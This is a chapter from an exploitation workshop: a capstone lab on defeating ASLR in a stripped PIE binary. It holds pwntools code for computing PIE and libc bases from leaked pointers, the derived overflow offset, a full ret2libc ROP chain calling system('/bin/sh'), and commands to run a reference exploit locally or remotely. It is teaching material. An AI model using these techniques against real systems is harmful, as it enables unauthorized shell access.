# 9. Capstone: rebase PIE and libc

This is where the guided exercises stop. You get a stripped PIE binary, a stack overflow, two leaked pointers, and no symbols. Rebase PIE, rebase libc, build the chain, call `system('/bin/sh')`. Nothing here is new, but this time nobody tells you which piece goes where. Work only on the local lab or a service you are explicitly authorized to test.

> **Hands-on:** this is the workshop's final exercise. Run `python3 tutorial.py guide capstone`.

Start with the binary, not the source:

```bash
make -C labs bin/capstone
file labs/bin/capstone
pwn checksec labs/bin/capstone
strings -a -t x labs/bin/capstone
readelf -h -l -d labs/bin/capstone
objdump -d -M intel labs/bin/capstone
```

The build is x86-64, stripped PIE with NX, full RELRO, and no stack canary. `readelf -d` should show `BIND_NOW`; together with the GNU_RELRO program header, that gives full RELRO. These properties prevent a GOT overwrite and make injected stack shellcode unsuitable, but they do not prevent ROP. Stripping removes the convenient local symbol names, so use the disassembly and dynamic PLT calls to identify the input routine.

The build recipe is in `labs/Makefile`. After attempting the binary-first exercise, compare your conclusions with `labs/src/capstone.c`. The complete reference solution is `labs/exploits/capstone_exploit.py`; try to derive your own version before reading it.

## Supplied facts and facts to derive

The target supplies two runtime pointers and then reads a binary-safe input. Its protocol is:

```text
banner: 0x...
puts: 0x...
Input:
```

The addresses vary with ASLR. The following are supplied facts, not values to copy between runs:

- The first pointer identifies a unique, NUL-terminated banner embedded in the executable.
- The second pointer is the resolved address of libc's `puts`.
- The input is one vulnerable read, and the exact target libc is needed for symbol and gadget offsets.

You must derive the banner's file-backed virtual address, both mapping bases, the saved-RIP offset, suitable libc gadgets, and the location of `'/bin/sh'`. A runtime address observed in GDB is not an offset and must not be hardcoded.

Use `strings` to identify the banner and pwntools to find its link-time RVA:

```python
from pwn import *

elf = ELF('labs/bin/capstone', checksec=False)
banner = b'pwnology-capstone-banner-7f3a\0'
banner_rva = next(elf.search(banner))
```

`ELF.search` searches the file's loaded segments; it does not disclose where ASLR placed them. With the first leak, compute:

```text
PIE base = leaked banner address - banner RVA
```

Set `elf.address` to that base if subsequent binary addresses are needed. Independently load the local or supplied libc, then compute:

```text
libc base = leaked puts address - libc symbol offset of puts
```

Only after assigning `libc.address` should you take gadget and string addresses from that `ELF` object. A different libc build can have different `puts`, `system`, `'/bin/sh'`, and gadget offsets.

## Recover the overflow offset and build the chain

Inspect the vulnerable routine's prologue and the address passed to `read`. With the deterministic `-O0 -fno-omit-frame-pointer` build, the disassembly shows a 64-byte local buffer at `rbp-0x40`. Saved RBP occupies the next eight bytes, so saved RIP is **72 bytes** from the buffer start. This offset is a fact derived from this build's frame, not a universal rule for every 64-byte buffer.

Find libc gadgets only after rebasing it:

```python
libc.address = puts_address - libc.sym.puts
bin_sh = next(libc.search(b'/bin/sh\0'))
rop = ROP(libc)
pop_rdi = rop.find_gadget(['pop rdi', 'ret']).address
ret = rop.find_gadget(['ret']).address
```

The chain needs `pop rdi; ret` to place `'/bin/sh'` in the first argument register, `system`, and `exit` so execution terminates cleanly when the command shell finishes. Include a plain `ret` immediately before `system`: after the vulnerable function's `ret` and the argument-pop gadget, this extra eight-byte stack adjustment makes `system` enter with `RSP % 16 == 8`, as required by the x86-64 System V ABI. After `system` returns, reuse `pop rdi; ret` to pass zero to `exit`; a second plain `ret` before `exit` preserves the required entry alignment.

In payload order, the reference chain is:

```text
72 padding bytes | pop rdi | '/bin/sh' | ret | system | pop rdi | 0 | ret | exit
```

Send the overflow only after receiving `Input:\n`. The reference solver pads the ROP payload with NUL bytes to the vulnerable read's full `0x200`-byte size, keeping the following shell command out of that read. Once the ROP chain starts the shell, send `echo CAPSTONE_OK; exit`. The marker must come back through the target's output; merely reaching `interactive()` or seeing no crash is not a successful validation.

Run the asserted reference solver locally:

```bash
python3 labs/exploits/capstone_exploit.py
```

It exits nonzero unless `CAPSTONE_OK` appears. To select a particular local libc, or to solve an authorized remote instance with its supplied libc:

```bash
python3 labs/exploits/capstone_exploit.py LIBC=/path/to/libc.so.6
python3 labs/exploits/capstone_exploit.py REMOTE HOST=127.0.0.1 PORT=9000 LIBC=/path/to/remote/libc.so.6
```

`REMOTE` deliberately requires `LIBC`; silently substituting the host's libc would invalidate the base arithmetic.

## Extension: audit the address arithmetic

Without changing the target, extend your solver to log the banner RVA, `puts` offset, and each rebased gadget address. In GDB or pwndbg, compare the computed PIE and libc bases with `info proc mappings` on one run, then repeat under a different ASLR layout. Add an assertion that both computed bases are page-aligned. Finally, explain why page alignment is a useful sanity check but cannot prove that the supplied libc is the correct build.
